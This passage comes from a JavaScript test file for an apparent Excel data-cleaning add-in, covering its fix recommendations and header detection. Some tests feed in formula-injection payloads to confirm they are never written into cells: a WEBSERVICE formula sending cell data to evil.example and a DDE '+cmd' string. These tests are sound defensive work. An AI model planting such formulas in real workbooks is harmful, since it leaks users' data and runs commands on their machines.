  assert.equal(ask(sc(["Item"], [["Pencl"]]), [mis], 0, { 0: "dismissed" }), null, "a dismissed row is not asked again");
  assert.equal(ask(sc(["Item"], [["Pencl"]]), [mis], 0, {}, { 0: {} }), null, "a fixed row is not asked again");
  assert.equal(ask(sc(["Item"], [["Pencl"]]), [{ ...mis, severity: null }]), null, "a row that is not flagged is not asked");
  assert.equal(ask({ ...sc(["Item"], [["Pencl"]]), sheet: RECEIPT }, [mis]), null, "the receipt sheet is never asked about");
  for (const reason of ['Item "Pencl" looks like a misspelling of "Pencil"', 'Plan "Std" looks like a short form of "Standard"', 'Item "east" is lowercase where the rest are capitalised']) // an Undo after a reload: the sentence stays, the guess does not
    assert.equal(ask(sc(["Item"], [["Pencl"]]), [{ severity: "Low", reason }]), null, "a guess's own sentence with no guess left is a card, never Looks right?: " + reason);
  const odd = { severity: "Low", reason: "Flagged by 1 of 3: Index is unusual relative to its local trend near 2024-03-11 00:00:00; Index jumped sharply near 2024-03-11 00:00:00" };
  const r = ask(sc(["Day", "Index"], [["a", 5]]), [odd]);
  assert.deepEqual([r.kind, r.ask, r.changes], ["right", ASK_RIGHT, undefined], "a row that is only unusual asks");
  assert.equal(ASK_RIGHT, "Looks right?");
  assert.equal(ask(sc(["Units"], [[""]]), [{ severity: "Low", reason: "Flagged by 0 of 4: Blank cell in column Units, which is otherwise filled" }], 0, {}, {}, { Units: [1, 2, 0, 3] }), null, "a blank has a note to read: a card");
  assert.equal(ask(sc(["Day"], [["x"]]), [{ severity: "Low", reason: "Flagged by 1 of 2: Duplicate of row 2" }]), null, "a double entry has a note to read: a card");
}

// auto-fix: only the engine's exact fixes, on known columns; text must match exactly for Undo
// undo auto-fixes never types a formula or writes off-grid, whatever the workbook's stored undo says (2026-10-15
// audit: a crafted .xlsx could carry its own undo record); real auto-fix records hold only plain text
assert.deepEqual(safeUndo([{ cell: "B3", old: "east " }, { cell: "Z1", old: '=WEBSERVICE("https://x/?"&A2)' },
  { cell: "B4", old: "＝1+1" }, { cell: "B5", old: "@SUM(1)" }, { cell: "B6", old: "+cmd|'/c calc'!A0" },
  { cell: "B7", old: -5 }, { cell: "B8", old: "-5" }, { cell: "Sheet2!A1", old: "x" }, { cell: "B9", old: null },
  { cell: "B10", old: "-west" }, { cell: "B11", old: ['=WEBSERVICE("https://x/?"&A2)'] }, { cell: "B12", old: { a: 1 } },
  { cell: "B13", old: true }, { cell: "B14", old: Infinity }]).map((w) => w.cell), ["B3", "B7", "B8", "B13"]);
assert.deepEqual(exactFixes([{ exact: { Region: "East" } }, null, { severity: "Low", likely: { Units: 5 } }, { exact: { Nope: "x" } }], ["Date", "Region"]),
  [{ k: 0, j: 1, value: "East" }]);
// AH-160: an exact fix the engine gives that Excel would read as a formula is never auto-written (a full-width ＝ is =)
assert.deepEqual(exactFixes([{ exact: { Region: '＝WEBSERVICE("https://evil.example/?"&A2)' } }, { exact: { Region: "+cmd" } },
  { exact: { Region: "-5" } }], ["Date", "Region"]), [{ k: 2, j: 1, value: "-5" }]);

// instant recommendation: data A1:C5, header row 1, limits on Units only
const cols = ["Date", "Region", "Units"];
const data = [["2026-01-06", "East", 40], ["2026-01-07", "West", -5], ["2026-01-08", "East", ""], ["2026-01-09", "East", 41]];
const lim = { Units: [10, 80, 0, 120] };
let rec = recommendFix(cols, data, 1, lim, "Flagged by 2 of 4: Units weird limit is 0; this is -5", 0, 0);
// no typo behind it: nothing is invented - a median card overwrote 169 delegates with 39 on a real sheet (2026-10-16)
assert.deepEqual(rec.changes, [], "past a limit with no known value: advice only, never a median");
assert.ok(rec.explanation.startsWith("Units is -5, past its limit of 0. Check it against the source; if it's right, leave it."), rec.explanation);
assert.equal(rec.guess, false);
assert.equal(recommendFix(cols, data, 1, lim, "Units weird limit is 0; this is -5 (likely 5)", 0, 0, { Units: 5 }).guess, false, "an obvious typo (-5 for 5) is not a guess");
// a value past the limits that the engine did NOT flag (a regular repeated toll; the row is flagged as a duplicate) stays
assert.deepEqual(recommendFix(cols, data, 1, lim, "Flagged by 1 of 3: Duplicate of row 2", 0, 0).changes, [], "only columns the engine flagged");
{ assert.deepEqual(["1234.50", "845.10\u00a0", "$1,234.50", "(500.00)", "-485.56", "22%"].map(numberOf), [1234.5, 845.1, 1234.5, -500, -485.56, 0.22]);
  assert.deepEqual(["12%", "12.5%", "22.25 %", "1,234.50", "$5"].map(formatOf), ["0%", "0.0%", "0.00%", "General", "General"]);
  const t = recommendFix(["Order", "Amount"], [["a", 5], ["b", "1,234.50"]], 1, {}, 'Amount "1,234.50" is typed as text, so Excel\'s SUM and AVERAGE skip it', 0, 0);
  assert.deepEqual(t.changes, [{ cell: "B3", new: "1234.5", format: "General" }], JSON.stringify(t.changes)); }
// AH-252: a minus written after the number ("830-") is exactly -830; only that exact shape, never a code
{ assert.deepEqual(["830-", "1,234.50-", "$99-", "830 -", "A-830-", "8-30-", "-830-", "1,23-"].map(numberOf), [-830, -1234.5, -99, NaN, NaN, NaN, NaN, NaN]);
  const m = recommendFix(["Order", "Amount"], [["a", 5], ["c", -7], ["b", "830-"]], 2, {}, 'Amount "830-" is typed as text, so Excel\'s SUM and AVERAGE skip it (the minus sign is after the number: -830)', 0, 0);
  assert.deepEqual(m.changes, [{ cell: "B4", new: "-830", format: "General" }], JSON.stringify(m.changes));
  assert.ok(m.explanation.includes("Accept types the number -830"), m.explanation);
  const l = recommendFix(["Code", "Amount"], [["ITM-204", 5], ["\u0130TM-204", 7]], 1, {}, 'Code "\u0130TM-204" has a lookalike letter (\u0130 for I), so it will not match "ITM-204"', 0, 0, null, null, { Code: "ITM-204" });
  assert.deepEqual(l.changes, [{ cell: "A3", new: "ITM-204" }], JSON.stringify(l.changes));
  assert.ok(l.guess && l.explanation.includes("lookalike letter") && !l.explanation.includes("misspelling"), l.explanation); }
// AH-152: a Total whose own formula is one row off, or typed over: the card writes the column's own formula (known, sent
// by the engine as R1C1), shown as Excel shows it for that row, ahead of the "does not add up" number
{ const odd = recommendFix(["Qty", "Price", "Total"], [[2, 5, 10], [3, 6, 21]], 1, { Total: [0, 50, 0, 90] },
    "Total 21 does not add up: Qty × Price = 18; Total uses a different formula from the other rows of its column", 0, 0,
    { Total: 18 }, [null, null, "=RC[-2]*R[1]C[-1]"], {}, { Total: "=RC[-2]*RC[-1]" });
  assert.deepEqual(odd.changes, [{ cell: "C3", new: "=A3*B3", r1c1: "=RC[-2]*RC[-1]" }], JSON.stringify(odd.changes));
  assert.ok(!odd.explanation.includes("Fix the cells it uses") && !odd.explanation.includes("one of these numbers is wrong")
    && odd.explanation.includes("Accept puts the column's own formula in its place"), odd.explanation);
  const typed = recommendFix(["Qty", "Price", "Total"], [[2, 5, 10], [3, 6, 250]], 1, {},
    "Total 250 does not add up: Qty × Price = 18; Total 250 is a typed number where the column's other rows use a formula", 0, 0,
    { Total: 18 }, [null, null, 250], {}, { Total: "=RC[-2]*RC[-1]" });
  assert.deepEqual(typed.changes, [{ cell: "C3", new: "=A3*B3", r1c1: "=RC[-2]*RC[-1]" }], "the formula, never the worked-out 18");
  assert.ok(typed.explanation.includes("Accept puts the column's formula back"), typed.explanation);
  assert.equal(r1c1ToA1("=SUM(R2C1:R[-1]C)+RC[-27]*R[1]C[1]+ROUND(RC[1],2)", 10, 27), "=SUM($A$2:AB9)+A10*AC11+ROUND(AC10,2)"); }
rec = recommendFix(cols, data, 0, lim, "x", 0, 0);
assert.deepEqual(rec.changes, [], "inside limits: no change");
assert.ok(rec.explanation.includes("Nothing here is clearly broken"));
rec = recommendFix(cols, data, 2, lim, "Flagged by 0 of 4: Blank cell in column Units, which is otherwise filled", 0, 0);
assert.deepEqual(rec.changes, [], "a blank gets no invented value (17,000 blanks-on-purpose were median-filled on one real sheet)");
assert.ok(rec.explanation.includes("Units is blank where the rest of the column is filled. Fill it in from the source."), rec.explanation);
assert.deepEqual(recommendFix(cols, data, 3, lim, "x", 0, 0).changes, [], "a blank elsewhere isn't touched");
rec = recommendFix(cols, data, 1, lim, "Units weird limit is 0; this is -5 (likely 5)", 4, 2, { Units: 5 }); // data starts at C5
assert.deepEqual(rec.changes, [{ cell: "E7", new: "5" }], "offset data: the fix lands in the sheet's own cell");
rec = recommendFix(cols, data, 0, null, 'Flagged by 1 of 4: Duplicate of row 2', 4, 0); // header in row 5
assert.ok(rec.explanation.includes("repeats row 6"), "duplicate row number shifts with the data: " + rec.explanation);
rec = recommendFix(cols, data, 0, null, 'Flagged by 1 of 4: Duplicate of row 2; Text "12O" in number column Units', 0, 0);
assert.ok(rec.explanation.includes("repeats row 2") && rec.explanation.includes('Units holds the text "12O"'), rec.explanation);
assert.deepEqual(recommendFix(cols, [["a", "b", 999]], 0, lim, "Units weird limit is 120; this is 999", 0, 0).changes, [], "no typo behind it: nothing written");
// the row's own arithmetic gives the value (the engine solved Total ÷ UnitCost): that is the fix, and the card says why
const ac = ["Units", "UnitCost", "Total"], ad = [[57, 2.99, 170.43], [-5, 2.99, 170.43], [49, 2.99, 146.51]];
rec = recommendFix(ac, ad, 1, { Units: [30, 70, 0, 100] }, "Units weird limit is 0; this is -5; Total 170.43 does not add up: Units × UnitCost = -14.95", 0, 0, { Units: 57 });
assert.deepEqual(rec.changes, [{ cell: "A3", new: "57" }]);
assert.ok(rec.explanation.startsWith("Units is -5, but the row's own numbers say 57 (Total 170.43 = Units × UnitCost)"), rec.explanation);
assert.equal(rec.guess, false, "arithmetic is not a guess");
// a sign flip the engine kept over a value worked out from a rounded rate: a typo card, never "the row's own numbers say"
rec = recommendFix(["Clicks", "Spend", "CPC"], [[3810, -3314.28, 0.87]], 0, { Spend: [100, 9000, 0, 20000] },
  "Spend -3314.28 does not add up: Clicks × CPC = 3314.7; Spend weird limit is 0; this is -3314.28 (likely 3314.28)", 0, 0, { Spend: 3314.28 });
assert.deepEqual(rec.changes, [{ cell: "B2", new: "3314.28" }]);
assert.ok(rec.explanation.startsWith("Spend is -3314.28, which looks like a typo for 3314.28 (sign flipped)") &&
  !rec.explanation.includes("own numbers") && !rec.explanation.includes("one of these numbers is wrong"), rec.explanation);
// a total that doesn't add up, no single cell out of range: say which numbers disagree, never "nothing is broken"
rec = recommendFix(ac, ad, 0, { Units: [30, 70, 0, 100] }, "Total 200 does not add up: Units × UnitCost = 170.43", 0, 0);
assert.deepEqual(rec.changes, []);
assert.ok(rec.explanation.startsWith("Total 200 does not add up: Units × UnitCost = 170.43, so one of these numbers is wrong") &&
  !rec.explanation.includes("Nothing here"), rec.explanation);
// AH-337: a ledger's row whose three cells disagree, no cell blamed: read like any sum, never "nothing is broken"
rec = recommendFix(["Debit", "Credit", "Amount"], [[0, 56529, -52929]], 0, {}, "Debit 0, Credit 56529 and Amount -52929 do not add up: Debit = Credit + Amount, off by 3600", 0, 0);
assert.ok(rec.explanation.startsWith("Debit 0, Credit 56529 and Amount -52929 do not add up: Debit = Credit + Amount, off by 3600, so one of these numbers is wrong") &&
  !rec.explanation.includes("Nothing here"), rec.explanation);
rec = recommendFix(["debit_total", "credit_total", "balance"], [[0, 50451.55, -504515.5]], 0, {},
  "debit_total 0, credit_total 50451.55 and balance -504515.5 do not add up: debit_total = credit_total + balance, off by 454063.95", 0, 0, { balance: -50451.55 });
assert.deepEqual(rec.changes, [{ cell: "C2", new: "-50451.55" }]);
assert.ok(rec.explanation.startsWith("balance is -504515.5, but the row's own numbers say -50451.55 (debit_total = credit_total + balance)"), rec.explanation);
rec = recommendFix(["Revenue", "Adjustments", "Net"], [[7496, -310, 0]], 0, {},
  "Revenue 7496, Adjustments -310 and Net 0 do not add up: Net = Revenue + Adjustments, off by 7186", 0, 0, {}, null, null, null, 0, { Net: 7186, Revenue: 310 });
assert.deepEqual(rec.choices, [{ cell: "A2", new: "310", col: "Revenue" }, { cell: "C2", new: "7186", col: "Net" }], JSON.stringify(rec));
// ...and a header with " - " in it is one column, never split: the card keeps the row's own numbers as the proof
rec = recommendFix(["Sales - East", "Sales - West", "Sales - Total"], [[5990, 129, 728]], 0, {},
  "Sales - Total 728 does not add up: Sales - East + Sales - West = 6119", 0, 0, { "Sales - East": 599 });
assert.ok(rec.explanation.startsWith("Sales - East is 5990, but the row's own numbers say 599 (Sales - Total 728 = Sales - East + Sales - West)"), rec.explanation);

// header below title rows; numeric year headers kept; dates converted using the first DATA row's format
let tg = tableFromGrid([["Cost Report"], ["Period 9"], [""], ["Code", "Item", "Budget"], ["03-1", "Pour", 500], ["03-2", "Form", 700]],
  null, 0, 0);
assert.deepEqual([tg.columns, tg.startRow, tg.rows.length], [["Code", "Item", "Budget"], 3, 2]);
tg = tableFromGrid([["($mm)", 2024, 2025], ["Revenue", 10, 12]], null, 4, 2);
assert.deepEqual([tg.columns, tg.startRow, tg.startCol], [["($mm)", 2024, 2025], 4, 2], "a year header is still the header");
tg = tableFromGrid([["Date", "Units"], [46028, 5]], [["General", "General"], ["m/d/yyyy", "0"]], 0, 0);
assert.deepEqual(tg.rows, [["2026-01-06", 5]]);
tg = tableFromGrid([[10], [11], [12], [110]], null, 0, 0);
assert.deepEqual([tg.columns, tg.rows, tg.startRow], [["Column A"], [[10], [11], [12], [110]], -1], "AH-298: no header row: Column A, every row is data");
tg = tableFromGrid([[2, 1], [3, 4]], null, 6, 2);
assert.deepEqual([tg.columns, tg.rows, tg.startRow, tg.startCol], [["Column C", "Column D"], [[2, 1], [3, 4]], 5, 2], "AH-298: letters follow the sheet's columns");
tg = tableFromGrid([[46028, 5], [46029, 6]], [["m/d/yyyy", "0"], ["m/d/yyyy", "0"]], 0, 0);
assert.deepEqual([tg.columns, tg.rows], [["Column A", "Column B"], [["2026-01-06", 5], ["2026-01-07", 6]]], "AH-298: a top row of dates is data too");
tg = tableFromGrid([[10]], null, 0, 0);
assert.deepEqual([tg.columns, tg.rows], [["Column A"], [[10]]], "AH-298: one number alone is a table of one row");
assert.deepEqual(tableFromGrid([["Amount"], [10], [11]], null, 0, 0).columns, ["Amount"], "AH-298: a text header is still the header");
tg = tableFromGrid([[46028, "East", 20, 2.5, 50], [46029, "West", 21, 3, 63]], [["m/d/yyyy", "General", "0", "0.00", "0"], ["m/d/yyyy", "General", "0", "0.00", "0"]], 0, 0);
assert.deepEqual([tg.columns, tg.rows[0], tg.startRow], [["Column A", "Column B", "Column C", "Column D", "Column E"], ["2026-01-06", "East", 20, 2.5, 50], -1], "AH-298: a first record with text and numbers is data, not the header");
tg = tableFromGrid([["Item", 2024, 2025], ["Pen", 3, 4]], null, 0, 0);
assert.deepEqual(tg.columns, ["Item", 2024, 2025], "AH-298: years over numbers are still a header");
tg = tableFromGrid([["Item", 45292, 45323], ["Pen", 3, 4]], [["General", "mmm-yy", "mmm-yy"], ["General", "0", "0"]], 0, 0);
assert.equal(tg.columns[0], "Item", "AH-298: month dates over plain numbers are still a header");
tg = tableFromGrid([["Item", 1, 2, 3], ["Pen", 5, 6, 7]], null, 0, 0);
assert.deepEqual(tg.columns, ["Item", 1, 2, 3], "AH-298: week numbers over numbers are still a header");
tg = tableFromGrid([["Account", 202401, 202402, 202403], ["Rent", 1000, 1000, 1000], ["Wages", 5000, 5100, 5200]], null, 0, 0);
assert.deepEqual([tg.columns, tg.startRow], [["Account", 202401, 202402, 202403], 0], "AH-298: YYYYMM periods over numbers are still a header");
tg = tableFromGrid([["Dept", 4000, 5000, 6100], ["Sales", 10, 20, 30], ["Ops", 11, 21, 31]], null, 0, 0);
assert.deepEqual([tg.columns, tg.startRow], [["Dept", 4000, 5000, 6100], 0], "AH-298: account codes over numbers are still a header");
tg = tableFromGrid([[2022, 2023, 2024], [10, 12, 14], [11, 13, 15], [12, 14, 16]], null, 0, 0);
assert.deepEqual([tg.columns, tg.startRow], [[2022, 2023, 2024], 0], "AH-298: a header of only years is still a header");
tg = tableFromGrid([["Item", 2100], ["Pen", 3]], null, 0, 0);
assert.deepEqual(tg.columns, ["Item", 2100], "AH-298: 2100 is the last year a header can hold");
tg = tableFromGrid([["Item", 2101], ["Pen", 3]], null, 0, 0);
assert.deepEqual(tg.columns, ["Column A", "Column B"], "AH-298: 2101 beside a label is a record");
tg = tableFromGrid([["Item", 0], ["Pen", 3]], null, 0, 0);
assert.deepEqual(tg.columns, ["Item", 0], "AH-298: 0 is the first whole number a header can hold");
tg = tableFromGrid([["Item", -1], ["Pen", 3]], null, 0, 0);
assert.deepEqual(tg.columns, ["Column A", "Column B"], "AH-298: -1 beside a label is a record");
tg = tableFromGrid([["Item", 45292], ["Pen", 3]], [["General", "mmm-yy"], ["General", "0"]], 0, 0);
assert.deepEqual(tg.columns, ["Item", 45292], "AH-298: a month date over plain numbers is a header");
tg = tableFromGrid([["Item", 45292], ["Pen", 45293]], [["General", "mmm-yy"], ["General", "mmm-yy"]], 0, 0);
assert.deepEqual(tg.columns, ["Column A", "Column B"], "AH-298: a date over dates is a record");
tg = tableFromGrid([["Item", 3000, 4000], ["Pen", 3, 4]], null, 0, 0);
assert.deepEqual(tg.columns, ["Item", 3000, 4000], "AH-298: numbers going up are a header");
tg = tableFromGrid([["Item", 4000, 3000], ["Pen", 3, 4]], null, 0, 0);
assert.deepEqual(tg.columns, ["Column A", "Column B", "Column C"], "AH-298: numbers going down are a record");
tg = tableFromGrid([["Item", 3000, 3000], ["Pen", 3, 4]], null, 0, 0);
assert.deepEqual(tg.columns, ["Column A", "Column B", "Column C"], "AH-298: a repeated number is no period list: a record");
tg = tableFromGrid([["Item", 3000.5, 4000.5], ["Pen", 3, 4]], null, 0, 0);
assert.deepEqual(tg.columns, ["Column A", "Column B", "Column C"], "AH-298: numbers with decimals going up are a record");
assert.equal(tableFromGrid([[""]], null, 0, 0), null, "AH-298: an empty cell is no table");
assert.equal(plainReason("Flagged by 1 of 4: Duplicate of row 5", {}, "\n", -1), "Duplicate of row 4", "AH-298: a table with no header row says the true sheet row of its twin");
assert.equal(plainReason("Flagged by 1 of 4: Duplicate of row 5", {}), "Duplicate of row 5", "AH-298: a table with its header in row 1 says the row as the engine counts it");
assert.equal(tableFromGrid([["Title only"]], null, 0, 0), null);
assert.equal(tableFromGrid([["A", "B"]], null, 0, 0), null, "header with no data");

// engine-spotted typo becomes the fix; wide columns are never median-overwritten
assert.equal(typoKind(2600, 26), "extra zeros, x100");
assert.equal(typoKind(0.26, 26), "missing zeros, ÷100");
assert.equal(typoKind(-26, 26), "sign flipped");
rec = recommendFix(cols, data, 1, lim, "Units weird limit is 0; this is -5 (likely 5)", 0, 0, { Units: 5 });
assert.deepEqual(rec.changes, [{ cell: "C3", new: "5" }]);
assert.ok(rec.explanation.startsWith("Units is -5, which looks like a typo for 5 (sign flipped)"), rec.explanation);
const wide = [["a", 100], ["b", 900], ["c", 15000], ["d", 2200], ["e", 400], ["f", 7000], ["g", 30000], ["h", 1300], ["i", 600], ["j", 5000], ["k", 999999]];
rec = recommendFix(["Id", "Paid"], wide, 10, { Paid: [0, 20000, 0, 40000] }, "Paid weird limit is 40000; this is 999999", 0, 0);
assert.deepEqual(rec.changes, [], "a huge value in a naturally wide column is not overwritten");
assert.ok(rec.explanation.includes("if it's right, leave it"), rec.explanation);
assert.equal(typoKind(-0.0201808419078588, 0.02018084191), "sign flipped", "a rounded fix still reads as a sign flip, not zeros");
// one slip changes one cell: three columns off by the same x1000 is a real row (California's fruit added up exactly)
const fr = ["Fresh", "Processed", "Total"], frd = [[2.1, 4.5, 6.6], [2791.8, 5944.6, 8736.4], [1.9, 3.2, 5.1]];
rec = recommendFix(fr, frd, 1, { Fresh: [0, 5, 0, 10], Processed: [0, 9, 0, 20], Total: [0, 12, 0, 30] },
  "Fresh weird limit is 10; this is 2791.8 (likely 2.7918); Processed weird limit is 20; this is 5944.6 (likely 5.9446); " +
  "Total weird limit is 30; this is 8736.4 (likely 8.7364)", 0, 0, { Fresh: 2.7918, Processed: 5.9446, Total: 8.7364 });
assert.deepEqual(rec.changes, [], "the same step in 3 cells is not 3 typos");
assert.ok(rec.explanation.includes("probably real or entered in other units"), rec.explanation);
// worth-a-check reasons say what to look for, never "Nothing here is clearly broken"
rec = recommendFix(["Id", "When"], [["a", "2084-03-01"]], 0, null, "When 2084-03-01 is far outside the column's dates (2018-01-02 to 2019-12-30)", 0, 0);
assert.ok(rec.explanation.includes("mistyped year") && !rec.explanation.includes("Nothing here"), rec.explanation);
const { UNCLEAR: U, SURE: S, wordsFor } = fixFeature;
assert.ok(S && !S.includes("Nothing here") && !S.includes("clearly broken"), `SURE: ${S}`);
assert.equal(S, "Something in this row doesn't fit the rest of the sheet. Check the values under Why it was flagged against your source, and correct any that are off.");
assert.equal(wordsFor(U, "Medium"), S);
assert.equal(wordsFor(U, "High"), S);
assert.equal(wordsFor(U, "Low"), U);
assert.equal(wordsFor("Check the year.", "High"), "Check the year.");
// AH-178: a year column's far year, and a column above the one it is at most on every other row: said, nothing written
rec = recommendFix(["Id", "year"], [["a", 2084]], 0, null, "year 2084 is far outside the column's years (1981 to 2022)", 0, 0);
assert.ok(rec.explanation.includes("mistyped year") && !rec.explanation.includes("Nothing here") && !rec.changes.length, rec.explanation);
rec = recommendFix(["Id", "p10", "p90"], [["a", 30.1, 14.1]], 0, null, "p10 30.1 is above p90 14.1, where p10 is at most p90 on 1199 of 1200 rows", 0, 0);
assert.ok(rec.explanation.includes("check both cells") && !rec.explanation.includes("Nothing here") && !rec.changes.length, rec.explanation);
// AH-182: a column pasted twice and a gene name turned into a date say what to look for, and write nothing
rec = recommendFix(["Id", "Series 2", "Series 3"], [["a", 5.2, 5.2]], 0, null, "Series 3 is the same 1,200 numbers as Series 2, row for row: was one column pasted twice?", 0, 0);
assert.ok(rec.explanation.includes("one series pasted") && !rec.explanation.includes("Nothing here") && !rec.changes.length, rec.explanation);
for (const reason of ['Gene "2-Sep" is a date among gene names: Excel turns names such as SEPT2 or MARCH1 into dates when they are typed or opened from a CSV',
  "Gene 38962 is the date 2006-09-02 as Excel stores it, a date among gene names: Excel turns names such as SEPT2 or MARCH1 into dates when they are typed or opened from a CSV"]) {
  rec = recommendFix(["Id", "Gene"], [["a", "2-Sep"]], 0, null, reason, 0, 0);
  assert.ok(rec.explanation.includes("format the column as Text") && !rec.explanation.includes("Nothing here") && !rec.changes.length, rec.explanation);
}
rec = recommendFix(["Id", "Day"], [["a", 7.3]], 0, null, "Day 7.3 is not a whole number: every other Day is", 0, 0);
assert.ok(rec.explanation.includes("check the decimal point"), rec.explanation);
// AH-55: a name's bound and a share over 100 say what to look for, and write nothing
rec = recommendFix(["Id", "Birth month"], [["a", 13]], 0, null, "Birth month 13 is outside what Birth month can be (1 to 12)", 0, 0);
assert.ok(rec.explanation.includes("a typing slip is the usual cause") && !rec.explanation.includes("Nothing here") && !rec.changes.length, rec.explanation);
rec = recommendFix(["Id", "Percent"], [["a", 200]], 0, null, "Percent 200 is over 100, and every other Percent is a share between 0 and 100", 0, 0);
assert.ok(rec.explanation.includes("a share of a whole over 100") && !rec.explanation.includes("Nothing here") && !rec.changes.length, rec.explanation);
// AH-56: an unfinished record, a skipped survey question and many layout blanks say what they are, and write nothing
for (const [reason, says] of [["7 of the 9 usually filled cells in this row are blank: an unfinished record (in a survey, a respondent who stopped answering)", "never entered"],
  ["Do you ever gamble? is unanswered in 13 of 550 rows: a survey question a respondent may skip", "chose to skip"],
  ["director is blank in 163 of 8807 rows where type would fill it, spread through the sheet", "the source does not have"]]) {
  rec = recommendFix(["Id", "Q"], [["a", ""]], 0, {}, reason, 0, 0);
  assert.ok(rec.explanation.includes(says) && !rec.explanation.includes("Nothing here") && !rec.changes.length, rec.explanation);
}
// AH-62: a column's own code for no value says what it means, and nothing is written over it
rec = recommendFix(["Id", "t_hh"], [["a", -9999]], 0, { t_hh: [60, 115, 50, 125] }, "t_hh -9999 is written 1375 times: the column's code for no value", 0, 0);
assert.ok(rec.explanation.includes('-9999 is how this sheet writes "no value"') && !rec.explanation.includes("Nothing here") && !rec.changes.length, rec.explanation);
// a lone top value (AH-29) is told what it is, never "just unusual together", and nothing is written
rec = recommendFix(["Id", "Fee"], [["a", 106500]], 0, { Fee: [5, 500000, 5, 22970000] }, "Fee 106500 stands alone above the rest of the column, whose next highest is 59985", 0, 0);
assert.ok(rec.explanation.includes("an extra zero or a slipped decimal point") && !rec.explanation.includes("unusual together") && !rec.changes.length, rec.explanation);
// a value its row's own arithmetic confirms (AH-74): said why it is probably real, nothing written over it
rec = recommendFix(["Id", "AnnualSalary", "Bonus", "TotalComp"], [["a", 1150000, 400000, 1550000]], 0,
  { Bonus: [1500, 9000, 1500, 22000] }, "Bonus 400000 is above its usual limit of 22000, but the row adds up (TotalComp = AnnualSalary + Bonus): worth a check", 0, 0, {}, null, {});
assert.ok(rec.explanation.includes("the row's own numbers agree") && !rec.explanation.includes("Nothing here") && !rec.changes.length, rec.explanation);
// AH-242: two cells of one row with the same advice get it once, naming both (a card said the paragraph twice)
const twin = "UnitPrice -9.01 is below its usual limit of 0, but the row adds up (Total = Qty x UnitPrice): worth a check; "
  + "Total -9.01 is below its usual limit of 0, but the row adds up (Total = Qty x UnitPrice): worth a check";
rec = recommendFix(["Id", "Qty", "UnitPrice", "Total"], [["a", 1, -9.01, -9.01]], 0, { UnitPrice: [1, 90, 0, 200], Total: [1, 90, 0, 200] }, twin, 0, 0, {}, null, {});
assert.equal(rec.explanation.split("agree with").length, 2, "the shared advice is said once: " + rec.explanation);
assert.ok(rec.explanation.startsWith("UnitPrice -9.01 and Total -9.01 are below their usual limit of 0, but the row adds up (Total = Qty x UnitPrice): worth a check: ")
  && rec.explanation.endsWith("Check them against the source."), rec.explanation);
assert.equal(plainReason(twin), "UnitPrice -9.01 and Total -9.01 are below their usual limit of 0, but the row adds up (Total = Qty x UnitPrice): worth a check");
assert.equal(plainReason(twin.replace("Total -9.01 is below", "Total 200 is above")).split("\n").length, 2, "different directions stay two lines");
// many blanks spread through a column are one note (AH-28): what they usually are, never a value written in
rec = recommendFix(["Id", "Age"], [["a", ""]], 0, {}, "Age is blank in 178 of 891 rows, spread through the sheet", 0, 0);
assert.ok(rec.explanation.includes("not known") && !rec.explanation.includes("Nothing here") && !rec.changes.length, rec.explanation);
rec = recommendFix(["Id", "Age"], [["a", "NA"]], 0, {}, 'Age is "NA" (no value) in 178 of 891 rows', 0, 0);
assert.ok(rec.explanation.includes("not known") && !rec.changes.length, rec.explanation);
// AH-45 review: those cells hold the word, so the card says to filter for it, never "for blanks" (it found none)
assert.ok(rec.explanation.includes('filter it for "NA"') && !rec.explanation.includes("blanks"), rec.explanation);
rec = recommendFix(["Patient", "Smoking status"], [["a", "Unknown"]], 0, {}, 'Smoking status is "Unknown" (no value) in 300 of 20000 rows', 0, 0);
assert.ok(rec.explanation.includes('filter it for "Unknown" and fill those in') && !rec.explanation.includes("blanks") && !rec.changes.length, rec.explanation);
rec = recommendFix(["Id", "Age"], [["a", ""]], 0, {}, "Age is blank in 178 of 891 rows, spread through the sheet", 0, 0);
assert.ok(rec.explanation.includes("filter it for blanks"), rec.explanation);
// a guess says what kind of guess: a short form is not "a misspelling, one letter off"
rec = recommendFix(["Id", "Plan"], [["a", "Std"]], 0, null, 'Plan "Std" looks like a short form of "Standard"', 0, 0, null, null, { Plan: "Standard" });
assert.deepEqual(rec.changes, [{ cell: "B2", new: "Standard" }]);
assert.ok(rec.explanation.startsWith('Plan says "Std", probably a short form of "Standard"'), rec.explanation);
// a lone x10 slip the engine flags past the USUAL limit (inside a skewed column's wide weird one): its typo fix
// stands - the pane checked only the weird limit, so Balance 169946 for 16994.65 got "may be real", no fix (2026-10-15)
rec = recommendFix(["Id", "Paid"], wide, 10, { Paid: [0, 20000, 0, 2000000] }, "Paid weird limit is 20000; this is 999999 (likely 99999.9)", 0, 0, { Paid: 99999.9 });
assert.deepEqual(rec.changes, [{ cell: "B12", new: "99999.9" }], "the engine's typo fix past the usual limit is offered");

// a formula cell is never overwritten: its inputs are what's wrong
rec = recommendFix(cols, data, 1, lim, "Units weird limit is 0; this is -5 (likely 5)", 0, 0, { Units: 5 }, ["", "", "=A3*2"]);
assert.deepEqual(rec.changes, [], "no write into a formula cell");
assert.ok(rec.explanation.startsWith("C3 is calculated by a formula"), rec.explanation);
assert.ok(!rec.explanation.includes("Replace") && !rec.explanation.includes("typo for"), "no contradicting advice");
assert.deepEqual(tableFromGrid([["A", "B"], [1, 2]], null, 0, 0, [["A", "B"], [1, "=A2*2"]]).calc, [[1, "=A2*2"]]);
// spelling variant -> the usual spelling
rec = recommendFix(["Dept", "Hours"], [["sales", 40]], 0, {}, "x", 0, 0, { Dept: "Sales" });
assert.deepEqual(rec.changes, [{ cell: "A2", new: "Sales" }]);

// one-column sheet still has a header; duplicate headers use the engine's names ("Dept", "Dept.1")
assert.deepEqual(tableFromGrid([["Sq Ft"], [1900], [2100]], null, 0, 0).columns, ["Sq Ft"]);
assert.deepEqual(tableFromGrid([["Dept", "Dept", "Dept"], ["a", "b", "c"]], null, 0, 0).columns, ["Dept", "Dept.1", "Dept.2"]);
rec = recommendFix(["Dept", "Dept.1"], [["sales", "ops"]], 0, {}, "x", 0, 0, { Dept: "Sales" });
assert.deepEqual(rec.changes, [{ cell: "A2", new: "Sales" }], "fix only the column the engine named");

// a repeated header is named the way the sheet names it: its own header and its column letter, never the engine's
// "Units.1" (AH-128). Every other column, and a value in quotes, stays as written
tg = tableFromGrid([["Item", "Units", "Units sold", "Units"], ["a", 1, 2, 3]], null, 0, 1);
assert.deepEqual(tg.columns, ["Item", "Units", "Units sold", "Units.1"]);
assert.equal(plainReason('Flagged by 1 of 2: Units.1 weird limit is 50; this is 900 (likely 90); Units sold 5 does not add up: Units + Units.1 = 4; Item "Units" looks like a misspelling of "Unit"', tg.names),
